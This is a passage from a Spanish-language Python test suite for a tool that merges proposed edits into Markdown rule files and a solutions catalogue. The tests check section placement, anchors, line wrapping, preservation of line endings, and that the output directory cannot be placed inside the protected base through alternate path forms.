        for uno, dos in (('Texto uno.', 'Texto dos.'), ('- Punto uno.', '- Punto dos.'), ('Texto uno.', '- Punto dos.')):
            with self.subTest(uno=uno, dos=dos):
                self.texto_acepta({'a': entrada(agregar(f'**Uno:**\n\n{uno}', seccion='Nunca')),
                                   'b': entrada(agregar(f'**Dos:**\n\n{dos}', seccion='Nunca'))})

    def test_un_parrafo_despues_de_una_lista_no_es_parte_de_ella(self):
        self.texto_acepta({'a': entrada(agregar('Publicar siempre pide su sí.', seccion='Nunca')),
                           'b': entrada(agregar('Esto sí se puede sin preguntar:\n\n- Borrar temporales.', seccion='Nunca'))})

    def test_dos_cambios_a_la_frase_que_encabeza_una_lista(self):
        frase = 'Antes de publicar se revisa la lista de pendientes con calma, se anota cada uno en la bitácora del día y se comprueba esto:'
        self.sembrar(X, f'# R\n\n{frase}\n\n- Uno.\n- Dos.\n')
        self.texto_acepta({'a': entrada(cambiar('con calma', 'con mucha calma y con tiempo de sobra')),
                           'b': entrada(cambiar('en la bitácora del día', 'en la bitácora')),
                           'c': entrada(agregar('- Tres.', tras='- Dos.'))})

    def test_dos_cambios_en_un_parrafo_largo_se_pueden_aprobar_en_cualquier_orden(self):
        # Según cuál entre primero, los renglones se cortan en otro lugar; las palabras son las mismas.
        frase = 'Antes de publicar se revisa la lista de pendientes con calma y se anota cada uno en la bitácora del proyecto, con la fecha.'
        self.sembrar(X, f'# R\n\n- {frase} {frase}\n'.replace('publicar', 'PUBLICAR', 1))
        e = {'a': entrada(cambiar('Antes de PUBLICAR se revisa', 'Antes de publicar cualquier cosa, por pequeña que parezca, se revisa')),
             'b': entrada(cambiar('con la fecha. Antes de publicar', 'con la fecha y la hora en que se hizo. Antes de publicar'))}
        self.texto_acepta(e)

    def test_un_espacio_que_no_se_parte_cuenta_como_espacio(self):
        self.sembrar(X, '# R\n\nEspera 5\u00a0minutos.\n')
        self.preparado(self.con_texto({'a': entrada(cambiar('Espera 5\u00a0minutos', 'Espera 10 minutos'))}))
        self.assertEqual(self.resultado(), '# R\n\nEspera 10 minutos.\n')


class LaSalida(Base):
    def setUp(self):
        super().setUp()
        self.e = self.con_texto({'a': entrada(agregar('- uno')), 'b': entrada(crear('reglas\\n.md'))})

    def test_una_salida_dentro_de_bt_se_rechaza_escrita_como_sea(self):
        enlace = os.path.join(self.raiz, 'atajo')
        self.union(enlace, self.bt)
        dentro = os.path.join(self.bt, 'sal')
        formas = {'derecha': dentro, 'el propio BT': self.bt, 'con mayúsculas': dentro.upper(),
                  'con diagonales': dentro.replace('\\', '/'), 'con ..': os.path.join(self.raiz, 'o', '..', 'bt', 'sal'),
                  'con punto final': self.bt + '.\\sal', 'BT con punto final': self.bt + '.',
                  'por una unión': os.path.join(enlace, 'sal'),
                  'en el buzón': os.path.join(self.bt, 'buzon', '_curacion', '2026-12-24')}
        for nombre, salida in formas.items():
            with self.subTest(forma=nombre):
                self.salida = salida
                r = self.preparar(self.e)
                self.assertNotEqual(r.returncode, 0, r.stdout)
                self.assertIn('la salida va fuera de la base', r.stderr)
                self.assertEqual(foto(self.bt), self.antes)
        with self.subTest('una vecina que empieza igual que BT sí sirve'):
            self.salida = self.bt + '-salida'
            self.preparado(self.e)

    def test_una_salida_dentro_de_bt_con_el_prefijo_largo_o_por_red_tambien_se_rechaza(self):
        # Con `\\?\` delante, o como `\\localhost\C$\…`, la ruta no «empieza» con BT, pero escribiría dentro de BT.
        formas = {'con el prefijo largo': '\\\\?\\' + os.path.join(self.bt, 'sal'), 'como aparato': '\\\\.\\' + os.path.join(self.bt, 'sal')}
        red = '\\\\localhost\\' + self.bt[0] + '$' + self.bt[2:]
        if os.path.isdir(red):
            formas['por la red de la propia máquina'] = os.path.join(red, 'sal')
        for nombre, salida in formas.items():
            with self.subTest(forma=nombre):
                self.salida = salida
                r = self.preparar(self.e)
                entro = os.path.isdir(os.path.join(self.bt, 'sal'))
                shutil.rmtree(os.path.join(self.bt, 'sal'), ignore_errors=True)
                self.assertFalse(entro, 'escribió dentro de BT: ' + r.stdout)
                self.se_detiene(r, 'letra de unidad')
        self.texto_sin_cambiar_nada('\\\\?\\' + self.repaso)
        self.assertIn('letra de unidad', self.correr('texto', '\\\\?\\' + self.repaso).stderr)

    def test_se_detiene_si_la_salida_no_esta_vacia_y_no_toca_lo_que_habia(self):
        escribir(os.path.join(self.salida, 'reglas', 'x.md'), 'lo de antes')
        escribir(os.path.join(self.raiz, 'un-archivo'), 'soy un archivo')
        antes = foto(self.salida)
        for nombre, salida in (('con cosas', self.salida), ('es un archivo', os.path.join(self.raiz, 'un-archivo'))):
            with self.subTest(salida=nombre):
                self.salida = salida
                r = self.preparar(self.e)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn('no está vacía', r.stderr)
        self.assertEqual(foto(os.path.join(self.raiz, 'salida')), antes)
        self.assertEqual(bytes_de(os.path.join(self.raiz, 'un-archivo')), b'soy un archivo')
        self.assertEqual(foto(self.bt), self.antes)
        with self.subTest('quedó una a medias de antes'):
            self.nueva_salida()
            escribir(f'{self.salida}.a-medias\\algo.md', 'de antes')
            r = self.preparar(self.e)
            self.assertIn('intento interrumpido', r.stderr)
            self.assertFalse(os.path.exists(self.salida))
            self.assertEqual(bytes_de(f'{self.salida}.a-medias\\algo.md'), b'de antes')

    def test_una_carpeta_de_salida_vacia_que_ya_existe_si_sirve(self):
        os.makedirs(self.salida)
        self.preparado(self.e)
        self.assertEqual(self.salieron(), ['reglas\\n.md', X])

    def test_si_falla_a_media_escritura_no_queda_ningun_archivo(self):
        # El segundo archivo que se intenta escribir truena: el primero ya estaba escrito.
        tropezar = '''
import builtins
de_verdad, escritos = builtins.open, []
def abrir(ruta, mode='r', *a, **k):
    if 'w' in mode:
        escritos.append(ruta)
        if len(escritos) == 2:
            raise {'disco': OSError(28, 'disco lleno'), 'control-c': KeyboardInterrupt()}[dato['clase']]
    return de_verdad(ruta, mode, *a, **k)
builtins.open = abrir
try:
    h.principal(dato['args'])
finally:
    builtins.open = de_verdad
'''
        for clase in ('disco', 'control-c'):
            with self.subTest(falla=clase):
                self.nueva_salida()
                args = ['preparar', self.repaso, self.salida, *self.pedidas(self.e)]
                r = self.hacer(lambda: exec(tropezar, {'h': h, 'dato': {'clase': clase, 'args': [*args, '--base', self.bt]}}))
                self.assertIn({'disco': 'disco lleno', 'control-c': 'KeyboardInterrupt'}[clase], r.stderr)
                self.assertFalse(os.path.exists(self.salida))
                self.nada_escrito()

    def test_si_un_archivo_no_se_puede_poner_no_deja_escritos_los_demas(self):
        # El segundo pide una carpeta donde ya hay un archivo.
        e = self.a_mano({'a': entrada(agregar('- uno')), 'b': entrada(crear('reglas\\x.md\\dentro.md'))})
        self.se_detiene(self.preparar(e), 'su carpeta no existe')


# ---------- d. Lo que no se toca queda byte por byte ----------
class ByteParaByte(Base):
    def test_saltos_marca_del_principio_y_final_quedan_como_estaban(self):
        antes = '# T\n\n## S\n\n- uno   \n\ttab\n\n\n## Z\n\nviejo texto  '
        despues = '# T\n\n## S\n\n- uno   \n\ttab\n- dos\n\n\n## Z\n\nnuevo texto  '
        casos, cambios = {}, []
        for bom in ('', '\ufeff'):
            for salto in ('\n', '\r\n'):
                for final in ('', '\n', '\n\n\n'):
                    nombre = f'reglas\\f{len(casos)}.md'
                    casos[nombre] = (bom, salto, final)
                    escribir(os.path.join(self.bt, nombre), bom + (antes + final).replace('\n', salto))
                    cambios += [cambiar('viejo', 'nuevo', nombre), agregar('- dos', nombre, seccion='S')]
        escribir(os.path.join(self.bt, 'reglas', 'quieto.md'), 'no me toques')
        self.antes = foto(self.bt)
        self.preparado(self.con_texto({'a': entrada(*cambios)}))
        self.assertEqual(self.salieron(), sorted(casos))
        for nombre, (bom, salto, final) in casos.items():
            with self.subTest(marca=bool(bom), salto=repr(salto), final=repr(final)):
                queda = bytes_de(os.path.join(self.salida, nombre))
                self.assertEqual(queda, (bom + (despues + final).replace('\n', salto)).encode())
        self.assertEqual(foto(self.bt), self.antes)

    def test_un_archivo_con_saltos_mezclados_se_detiene(self):
        for i, (nombre, crudo) in enumerate((('uno de Windows entre normales', 'a\r\nb\nc\n'),
                                             ('uno normal entre los de Windows', 'a\r\nb\r\nc\n'))):
            with self.subTest(caso=nombre):
                archivo = f'reglas\\m{i}.md'
                self.sembrar(archivo, crudo)
                self.texto_se_niega({'a': entrada(agregar('- z', archivo))}, 'mezcla dos clases de saltos')
                self.se_detiene(self.preparar(self.a_mano({'a': entrada(agregar('- z', archivo))})), 'mezcla')


# ---------- e. Agregar ----------
class Agregar(Base):
    def probar(self, casos):
        """Cada caso en su archivo: (lo que hay, lo que se agrega, cómo queda). Todos en un solo repaso."""
        cambios = []
        for i, (antes, c, _) in enumerate(casos.values()):
            self.sembrar(f'reglas\\c{i}.md', antes)
            cambios.append({**c, 'archivo': f'reglas\\c{i}.md'})
        self.preparado(self.con_texto({'a': entrada(*cambios)}))
        for i, (nombre, (_, _, despues)) in enumerate(casos.items()):
            with self.subTest(caso=nombre):
                self.assertEqual(self.resultado(f'reglas\\c{i}.md'), despues)

    def test_al_final_de_una_seccion_con_listas_parrafos_y_tablas(self):
        s = lambda cuerpo: f'# T\n\n## S\n\n{cuerpo}\n\n## Z\n\nfin\n'
        en_s = lambda que: agregar(que, seccion='S')
        self.probar({
            'punto tras lista': (s('- uno\n- dos'), en_s('- tres'), s('- uno\n- dos\n- tres')),
            'punto tras lista con renglón seguido': (s('- uno\n  sigue'), en_s('- dos'), s('- uno\n  sigue\n- dos')),
            'punto tras párrafo': (s('Texto.'), en_s('- tres'), s('Texto.\n\n- tres')),
            'párrafo tras lista': (s('- uno'), en_s('Nota.'), s('- uno\n\nNota.')),
            'párrafo tras párrafo': (s('Texto.'), en_s('Nota.'), s('Texto.\n\nNota.')),
            'fila tras tabla': (s('| a |\n|---|\n| 1 |'), en_s('| 2 |'), s('| a |\n|---|\n| 1 |\n| 2 |')),
            'párrafo tras tabla': (s('| a |\n|---|\n| 1 |'), en_s('Nota.'), s('| a |\n|---|\n| 1 |\n\nNota.')),
            'sección vacía': ('# T\n\n## S\n## Z\n', en_s('- a'), '# T\n\n## S\n\n- a\n\n## Z\n'),
            'última sección del archivo': ('## S\n\n- a\n', en_s('- b'), '## S\n\n- a\n- b\n'),
            'al final del archivo': ('## S\n\nx\n', agregar('- b'), '## S\n\nx\n\n- b\n'),
        })

    def test_las_subsecciones_son_parte_de_la_seccion(self):
        antes = '## S\n\n- a\n\n### Sub\n\n- b\n\n## Z\n\n- z\n'
        con_c = '## S\n\n- a\n\n### Sub\n\n- b\n- c\n\n## Z\n\n- z\n'
        self.probar({
            'a la sección': (antes, agregar('- c', seccion='S'), con_c),
            'a la subsección': (antes, agregar('- c', seccion='Sub'), con_c),
            'una subsección antes de otra de su nivel': (
                '## S\n\n### A\n\n- a\n\n### B\n\n- b\n', agregar('- c', seccion='A'), '## S\n\n### A\n\n- a\n- c\n\n### B\n\n- b\n'),
        })

    def test_un_titulo_dentro_de_una_cerca_de_codigo_no_cuenta(self):
        cerca = '```md\n## Falso\n## S\n~~~\n```'
        self.probar({
            'no corta la sección': (f'## S\n\n{cerca}\n\n## Z\n', agregar('- a', seccion='S'), f'## S\n\n{cerca}\n\n- a\n\n## Z\n'),
            'nueva aunque el nombre salga en la cerca': (
                f'## S\n\n{cerca}\n', agregar('- a', seccion='Falso', nueva=True), f'## S\n\n{cerca}\n\n## Falso\n\n- a\n'),
        })
        self.sembrar('reglas\\f.md', f'## S\n\n{cerca}\n')
        self.texto_se_niega({'a': entrada(agregar('- a', 'reglas\\f.md', seccion='Falso'))}, 'hay 0 secciones')

    def test_unas_comillas_triples_en_una_frase_no_abren_una_cerca(self):
        # «```npm test``` sirve» es código dentro de una frase. Tomado como una cerca abierta, los títulos de abajo
        # dejarían de verse y «sección nueva» crearía otra sección con un nombre que ya está.
        self.sembrar('reglas\\f.md', '# R\n\n```npm test``` sirve.\n\n## Nunca\n\n- x\n')
        self.texto_se_niega({'a': entrada(agregar('- y', 'reglas\\f.md', seccion='Nunca', nueva=True))}, 'la sección «Nunca»')
        self.preparado(self.con_texto({'a': entrada(agregar('- y', 'reglas\\f.md', seccion='Nunca'))}))
        self.assertEqual(self.resultado('reglas\\f.md').count('## Nunca'), 1)

    def test_seccion_repetida_inexistente_y_nueva(self):
        self.sembrar('reglas\\r.md', '## S\n\n- a\n\n## S\n\n- b\n')
        for nombre, c, motivo in (('repetida', agregar('- c', 'reglas\\r.md', seccion='S'), 'hay 2 secciones'),
                                  ('repetida aunque diga nueva', agregar('- c', 'reglas\\r.md', seccion='S', nueva=True), 'hay 2'),
                                  ('inexistente', agregar('- c', seccion='No hay'), 'hay 0 secciones'),
                                  ('con otras mayúsculas', agregar('- c', seccion='nunca'), 'hay 0 secciones')):
            with self.subTest(seccion=nombre):
                self.texto_se_niega({'a': entrada(c)}, motivo)
                self.se_detiene(self.preparar(self.a_mano({'a': entrada(c)})), motivo)
        # Dos propuestas que piden la misma sección nueva comparten una.
        self.preparado(self.con_texto({'a': entrada(agregar('- uno', seccion='N', nueva=True)),
                                       'b': entrada(agregar('- dos', seccion='N', nueva=True))}))
        self.assertEqual(self.resultado(), (REGLAS + '\n## N\n\n- uno\n- dos\n').replace('\n', '\r\n'))

    def test_tras_un_renglon_sin_contar_su_sangria(self):
        lista = '- a\n  - hijo\n- b\n'
        self.probar({
            'con sangría': (lista, agregar('  - otro', tras='- hijo'), '- a\n  - hijo\n  - otro\n- b\n'),
            'último de su párrafo': ('uno\ndos\n\ntres\n', agregar('cuatro', tras='dos'), 'uno\ndos\n\ncuatro\n\ntres\n'),
            'último renglón': ('uno\ndos\n', agregar('tres', tras='dos'), 'uno\ndos\n\ntres\n'),
        })

    def test_tras_no_parte_un_parrafo_ni_un_punto_de_lista(self):
        self.sembrar('reglas\\p.md', 'Primera parte de un párrafo\nque sigue aquí.\n\n- un punto\n  que sigue\n\nSuelto\n  con sangría\n'
                     '\n- padre\n  - hijo\n')
        for tras in ('Primera', '- un punto', 'Suelto', '- padre'):
            with self.subTest(tras=tras):
                c = agregar('- z', 'reglas\\p.md', tras=tras)
                self.texto_se_niega({'a': entrada(c)}, 'sigue en el renglón de abajo')
                self.se_detiene(self.preparar(self.a_mano({'a': entrada(c)})), 'sigue en el renglón de abajo')

    def test_tras_una_fila_de_tabla_solo_entra_otra_fila(self):
        tabla = '# T\n\n| a | b |\n|---|---|\n| 1 | 2 |\n| 3 | 4 |\n'
        self.sembrar('reglas\\t.md', tabla)
        self.texto_se_niega({'a': entrada(agregar('- z', 'reglas\\t.md', tras='| 1 |'))}, 'solo puede entrar otra fila')
        self.probar({'otra fila': (tabla, agregar('| 5 | 6 |', tras='| 1 |'), tabla.replace('| 3', '| 5 | 6 |\n| 3')),
                     'tras la última, lo que sea': (tabla, agregar('- z', tras='| 3 |'), tabla + '\n- z\n')})

    def test_tras_entra_entre_dos_puntos_numerados(self):
        self.probar({'numerada': ('1. uno\n2. dos\n', agregar('1. medio', tras='1. uno'), '1. uno\n1. medio\n2. dos\n'),
                     'con renglón de más': ('1. uno\n   sigue\n2. dos\n', agregar('1. medio', tras='sigue'), '1. uno\n   sigue\n1. medio\n2. dos\n')})

    def test_una_seccion_que_ya_existe_no_es_nueva(self):
        # El piloto leería «sección nueva» y no lo es.
        self.texto_se_niega({'a': entrada(agregar('- uno', seccion='Nunca', nueva=True))}, 'a: la sección «Nunca» de reglas\\x.md ya existía')
        r = self.preparado(self.con_texto({'a': entrada(agregar('- uno', seccion='N', nueva=True)), 'b': entrada(agregar('- dos', seccion='N', nueva=True))}))
        self.assertNotIn('Ya estaba', r.stdout, 'la abrió la primera: no existía')

    def test_tras_no_parte_un_parrafo_cuyo_renglon_de_abajo_empieza_con_numero_o_gato(self):
        # «2024. …» y «#5 …» a media frase no son lista ni título: si contaran como tal, el párrafo se partiría.
        for i, (antes, abajo) in enumerate((('El cambio entró en el', '2024. Desde entonces manda.'),
                                            ('Mira el aviso número', '#5 de la lista, que manda.'))):
            with self.subTest(abajo=abajo):
                self.nueva_salida()
                self.sembrar(f'reglas\\p{i}.md', f'{antes}\n{abajo}\n')
                self.guardar_repaso({'a': entrada(agregar('- z', f'reglas\\p{i}.md', tras=antes[:8]))})
                if self.correr('texto', self.repaso).returncode != 0:
                    continue
                self.preparado(self.leer_repaso())
                self.assertIn(f'{antes}\n{abajo}', self.resultado(f'reglas\\p{i}.md'), 'partió el párrafo')

    def test_tras_dentro_de_una_cerca_no_corta_ni_agrega_renglones(self):
        largo = 'comando ' + '--opcion ' * 20 + 'fin'
        antes = '## S\n\n```sh\npaso uno\npaso dos\n```\n'
        tildes = '~~~sh\npaso uno\n~~~\n'  # `tras` no puede llevar comillas invertidas
        self.probar({
            'entre dos pasos': (antes, agregar(largo, tras='paso uno'), f'## S\n\n```sh\npaso uno\n{largo}\npaso dos\n```\n'),
            'tras la apertura': (tildes, agregar(largo, tras='~~~sh'), f'~~~sh\n{largo}\npaso uno\n~~~\n'),
            'sangrado dentro': (antes, agregar('    paso tres', tras='paso dos'),
                                '## S\n\n```sh\npaso uno\npaso dos\n    paso tres\n```\n'),
        })

    def test_al_final_no_se_pierde_porque_otra_seccion_diga_lo_mismo(self):
        self.sembrar(X, '# R\n\n## Permitido\n\n- Leer.\n\n## Nunca\n\n- Borrar.\n')
        self.tandas({'a': entrada(agregar('- Guardar copia.', seccion='Permitido')), 'b': entrada(agregar('- Guardar copia.'))},
                    ('a', 'b'))
        self.assertEqual(self.en_bt().count('- Guardar copia.'), 2)


class ElAncla(Base):
    def test_se_detiene_si_no_hay_exactamente_un_sitio(self):
        casos = {
            'tras que no está': (agregar(tras='- No existe.'), 'hay 0 renglones'),
            'tras dos veces': (agregar(tras='Repetido.'), 'hay 2 renglones'),
            'tras vacío': (agregar(tras=''), '`tras` está vacío'),
            'reemplazar lo que no está': (cambiar('- No existe.', '- Otro.'), 'hay 0 veces'),
            'reemplazar lo que está dos veces': (cambiar('Repetido.', '- Otro.'), 'hay 2 veces'),
            'falta el archivo': (agregar(archivo='reglas\\no.md'), 'reglas\\no.md no existe'),
            'crear lo que ya existe': (crear(X), 'ya existe'),
            'el número de solución ya existe': ({**solucion(1, contenido='## EJ-1 · x'), 'id': 'EJ-1'}, 'ya existe'),
        }
        for nombre, (malo, motivo) in casos.items():
            with self.subTest(caso=nombre):
                e = {'a': entrada(agregar('- uno')), 'b': entrada(malo)}
                self.texto_se_niega(e, motivo)
                # Y `preparar` se niega solo, sin dejar salir tampoco la buena.
                self.se_detiene(self.preparar(self.a_mano(e)), motivo)


# ---------- f. Soluciones ----------
class Soluciones(Base):
    """En el catálogo con el que nace la base: un renglón en la tabla y una sección por solución."""

    def test_su_renglon_en_la_tabla_y_su_seccion_al_final(self):
        nace = self.en_bt(CAT)
        self.assertIn(FILA_EJ, nace)
        entradas = {'a': entrada(solucion(10, 'Red', 'Diez')), 'b': entrada(solucion(2, 'Terminal', 'Dos')),
                    'c': entrada({**solucion(1, 'Audio', 'Uno', '## PC-1 · Uno\n\nReinicia.'), 'id': 'PC-1'})}
        e = self.con_texto(entradas)
        self.preparado(e)
        # Por número entre las de sus mismas letras; las demás no se mueven.
        filas = '| RED-2 | Dos | Terminal |\n| RED-10 | Diez | Red |\n| PC-1 | Uno | Audio |\n'
        self.assertEqual(self.resultado(CAT), nace.replace(FILA_EJ, FILA_EJ + filas) + ''.join(
            f"\n{x['cambios'][0]['contenido']}\n" for x in e.values()))
        # En cualquier orden, y cuando la primera ya entró.
        self.nueva_salida()
        self.tandas(entradas, ('b', 'c'), ('a',))
        self.assertIn(FILA_EJ + filas, self.en_bt(CAT))

    def test_un_catalogo_con_saltos_de_windows_los_conserva(self):
        self.sembrar(CAT, self.en_bt(CAT), crlf=True)
        self.preparado(self.con_texto({'a': entrada(solucion(2))}))
        queda = self.resultado(CAT)
        self.assertEqual(queda.count('\n'), queda.count('\r\n'))
        self.assertIn('| RED-2 | No abre | Terminal |\r\n\r\n## EJ-1', queda)

    def test_en_una_tabla_que_se_quedo_sin_renglones(self):
        # La plantilla pide borrar su ejemplo cuando llegue la primera de verdad.
        nace = self.en_bt(CAT)
        self.sembrar(CAT, nace[:nace.index(FILA_EJ)])
        self.preparado(self.con_texto({'a': entrada(solucion(1))}))
        self.assertTrue(self.resultado(CAT).endswith('|---|---|---|\n| RED-1 | No abre | Terminal |\n\n## RED-1 · No abre\n\n- **Solución:** reinicia.\n'))

    def test_la_primera_de_verdad_toma_el_lugar_del_ejemplo(self):
        # Como dice REPASO.md, aunque en el mismo repaso vengan otras y entren antes.
        nace = self.en_bt(CAT)
        seccion = nace[nace.index('## EJ-1'):].rstrip()
        entradas = {'a': entrada(cambiar(FILA_EJ.rstrip(), '| RED-1 | Se corta | Red |', CAT), cambiar(seccion, '## RED-1 · Se corta\n\nReinicia.', CAT)),
                    'b': entrada(solucion(2))}
        queda = nace.replace(FILA_EJ, '| RED-1 | Se corta | Red |\n| RED-2 | No abre | Terminal |\n').replace(seccion, '## RED-1 · Se corta\n\nReinicia.')
        self.tandas(entradas, ('b',), ('a',))
        self.assertEqual(self.en_bt(CAT), queda + '\n## RED-2 · No abre\n\n- **Solución:** reinicia.\n')

    def test_se_detiene_con_un_numero_repetido_o_sin_donde_ponerla(self):
        nace = self.en_bt(CAT)
        casos = {
            'solo en la tabla': (nace.replace(FILA_EJ, f'{FILA_EJ}| red-07 | Solo fila | Red |\n'), [solucion(7)], 'la RED-7 ya existe'),
            'solo su sección': (nace + '\n## RED-8 · Solo sección\n', [solucion(8)], 'la RED-8 ya existe'),
            'dos propuestas con el mismo número': (nace, [solucion(2, sintoma='A'), solucion(2, sintoma='B')], 'p0 y p1 usan la RED-2'),
            'no hay tabla': ('# Catálogo\n', [solucion(2)], 'no encuentro la tabla'),
            'una tabla con otras columnas': (nace.replace('| Tema |', '| Tema | Visto |').replace('|---|\n', '|---|---|\n'), [solucion(2)], 'no encuentro la tabla'),
            'escrita como párrafo': (nace, [en_parrafo(2)], 'cada solución es una sección que empieza con «## S-02 · »'),
            'como sección, y las suyas son párrafos': (EN_PARRAFOS, [solucion(2)], 'cada solución es un párrafo que empieza con «**RED-2 · »'),
        }
        for nombre, (catalogo, cambios, motivo) in casos.items():
            with self.subTest(caso=nombre):
                self.sembrar(CAT, catalogo)
                e = {f'p{i}': entrada(c) for i, c in enumerate(cambios)}
                self.texto_se_niega(e, motivo)
                self.se_detiene(self.preparar(self.a_mano(e)), motivo)
        for mal in ('red-2', 'RED2', 'RED-0', 'RED-', '2', 'RED-2 ', 'RÉD-2', 'TERMINA-2', 'RED-12345', 'RED-00001'):
            with self.subTest(id=mal):
                self.texto_se_niega({'a': entrada({**solucion(2), 'id': mal, 'contenido': f'## {mal} · x'})}, 'ALTO: a: `id` ')


class SolucionesEnParrafos(Base):
    """En un catálogo con la otra forma: cada solución es un párrafo en la sección de su tema."""

    def setUp(self):
        super().setUp()
        self.sembrar(CAT, EN_PARRAFOS)

    def test_su_renglon_en_orden_de_numero_y_su_parrafo_en_su_seccion(self):
        e = self.con_texto({'a': entrada(en_parrafo(4, 'Red', 'Cuatro')), 'b': entrada(en_parrafo(2, 'Consola', 'Dos')),
                            'c': entrada(en_parrafo(5, 'Audio', 'Cinco', nueva=True))})
        self.preparado(e)
        queda = EN_PARRAFOS.replace('| S-01 | Se traba | Consola |\n', '| S-01 | Se traba | Consola |\n| S-02 | Dos | Consola |\n')
        queda = queda.replace('| S-03 | No conecta | Red |\n',
                              '| S-03 | No conecta | Red |\n| S-04 | Cuatro | Red |\n| S-05 | Cinco | Audio |\n')
        queda = queda.replace('Cierra y abre.\n', 'Cierra y abre.\n\n**S-02 · Dos.** Reinicia.\n')
        queda += '\n**S-04 · Cuatro.** Reinicia.\n\n## Audio\n\n**S-05 · Cinco.** Reinicia.\n'
        self.assertEqual(self.resultado(CAT), queda)
        # Un número menor que todos va antes del primero.
        self.sembrar(CAT, EN_PARRAFOS.replace('S-01', 'S-02'))
        self.nueva_salida()
        self.preparado(self.con_texto({'a': entrada(en_parrafo(1, sintoma='Uno'))}))
        self.assertIn('|---|---|---|\n| S-01 | Uno | Consola |\n| S-02 | Se traba |', self.resultado(CAT))

    def test_se_detiene_con_un_numero_repetido_o_sin_donde_ponerla(self):
        solo_fila = EN_PARRAFOS.replace('| S-03 |', '| S-07 | Solo fila | Red |\n| S-03 |')
        solo_parrafo = EN_PARRAFOS + '\n**S-08 · Solo párrafo.** x\n'
        casos = {
            'ya está': (EN_PARRAFOS, [en_parrafo(3)], 'la S-03 ya existe'),
            'ya está escrito sin cero': (EN_PARRAFOS.replace('S-03', 'S-3'), [en_parrafo(3)], 'la S-03 ya existe'),
            'solo en la tabla': (solo_fila, [en_parrafo(7)], 'la S-07 ya existe'),
            'solo su párrafo': (solo_parrafo, [en_parrafo(8)], 'la S-08 ya existe'),
            'dos propuestas con el mismo número': (EN_PARRAFOS, [en_parrafo(2, sintoma='A'), en_parrafo(2, sintoma='B')], 'p0 y p1 usan la S-02'),
            'su sección no está': (EN_PARRAFOS, [en_parrafo(2, 'Audio')], 'hay 0 secciones'),
        }
        for nombre, (catalogo, cambios, motivo) in casos.items():
            with self.subTest(caso=nombre):
                self.sembrar(CAT, catalogo)
                e = {f'p{i}': entrada(c) for i, c in enumerate(cambios)}
                self.texto_se_niega(e, motivo)
                self.se_detiene(self.preparar(self.a_mano(e)), motivo)


# ---------- g. Reemplazar ----------
class Reemplazar(Base):
    def test_vuelve_a_cortar_con_la_sangria_de_la_lista_y_no_corta_cercas_ni_tablas(self):
        antes = ('## S\n\n- corto uno\n  - anidado dos\n10. numerado tres\n\nparrafo cuatro\n\n```sh\ncomando viejo\n```\n\n'
                 '| a | b |\n|---|---|\n| celda | x |\n')
        self.sembrar('reglas\\g.md', antes)
        largo = ' '.join(['palabra'] * 30)
        cambios = [cambiar(viejo, f'{viejo} {largo}', 'reglas\\g.md') for viejo in
                   ('corto uno', 'anidado dos', 'numerado tres', 'parrafo cuatro', 'comando viejo', 'celda')]
        self.preparado(self.con_texto({'a': entrada(*cambios)}))
        queda = self.resultado('reglas\\g.md')
        self.assertEqual(queda.split(), antes.replace('corto uno', f'corto uno {largo}').replace('anidado dos', f'anidado dos {largo}')
                         .replace('numerado tres', f'numerado tres {largo}').replace('parrafo cuatro', f'parrafo cuatro {largo}')
                         .replace('comando viejo', f'comando viejo {largo}').replace('celda', f'celda {largo}').split())
        renglones = queda.split('\n')
        for empieza, sangria in (('- corto', 2), ('  - anidado', 4), ('10. numerado', 4), ('parrafo', 0)):
            with self.subTest(renglon=empieza):
                i = next(i for i, r in enumerate(renglones) if r.startswith(empieza))
                self.assertLessEqual(len(renglones[i]), 118)
                sigue = renglones[i + 1]
                self.assertEqual(len(sigue) - len(sigue.lstrip()), sangria, repr(sigue))
                self.assertTrue(sigue.lstrip().startswith('palabra'), repr(sigue))
        with self.subTest('cerca y tabla enteras'):
            self.assertIn(f'\ncomando viejo {largo}\n```', queda)
            self.assertIn(f'\n| celda {largo} | x |\n', queda)

    def test_un_espacio_acepta_un_salto_con_su_sangria_pero_no_un_renglon_en_blanco(self):
        casos = [('uno dos', 'uno   dos', True), ('uno dos', 'uno\n   dos', True), ('uno\ndos', 'uno dos', True),
                 ('uno dos', 'uno\n\ndos', False), ('uno dos', 'uno\n  \ndos', False), ('uno\n\ndos', 'uno dos', False),
                 ('uno\n\ndos', 'uno\ndos', False), ('uno\n\ndos', 'uno\n\ndos', True), ('  - a', ' - a', False)]
        halla = self.evaluar('sale = [bool(h.hallar(p, t)) for p, t, _ in dato]', casos)
        for (pedazo, texto, si), visto in zip(casos, halla):
            with self.subTest(pedazo=pedazo, texto=texto):
                self.assertEqual(visto, si)
        self.assertEqual(self.evaluar("sale = h.hallar('a b', 'x a\\n  b y')"), [(2, 7)])


# ---------- h. El corte de renglones ----------
CORTES = r'''
import random, re
az = random.Random(137)
# Lo que Markdown leería como lista, título, cita o raya si quedara al principio de un renglón.
BLOQUE = re.compile(r'\s*(?:(?:[-*+]|\d+[.)])(?:\s|$)|#{1,6}(?:\s|$)|>|(?:-{3,}|=+|\*{3,}|_{3,})\s*$)')
SIGNOS = ['-', '*', '+', '>', '=', '---', '#', '###', '1.', '12)']


def palabra():
    return ''.join(az.choice('abcdeñá') for _ in range(az.randint(1, 11)))


def comando():
    return '`' + ' '.join(az.choice(['git', '--force', '-', '>', '1.', '#', 'C:\\x']) for _ in range(az.randint(2, 7))) + '`'


fallas, cortados = [], 0
for i in range(1500):
    piezas = []
    largo = az.randint(100, 420)
    while sum(len(p) + 1 for p in piezas) < largo:
        que = az.random()
        piezas.append(az.choice(SIGNOS) if que < 0.2 else comando() if que < 0.28 else palabra())
    renglon = az.choice(['', '- ', '  - ', '10. ', '* ', '  ']) + 'x ' + ' '.join(piezas)
    queda = h.doblar(renglon).split('\n')
    cortados += len(queda) > 1
    if '\n'.join(queda).split() != renglon.split():
        fallas.append(['cambió palabras', renglon])
    for c in re.findall(r'`[^`]+`', renglon):
        if not any(c in r for r in queda):
            fallas.append(['partió un comando', c, queda])
    for r in queda[1:]:
        if BLOQUE.match(r):
            fallas.append(['un renglón nuevo empieza como otra cosa', r])
    if any(len(r) > 118 for r in queda):
        fallas.append(['quedó más ancho', queda])

largo = 'palabra ' * 30 + 'fin'
for nombre, entero in (('tabla', f'| {largo} |'), ('fila sangrada', f'  | {largo} |'), ('título', f'## {largo}'),
                       ('cerca', f'```\n{largo}\n- {largo}\n```'), ('cerca de tildes', f'~~~\n```\n{largo}\n~~~')):
    if h.doblar(entero) != entero:
        fallas.append(['cortó una ' + nombre])
sale = {'cortados': cortados, 'fallas': fallas[:5]}
'''


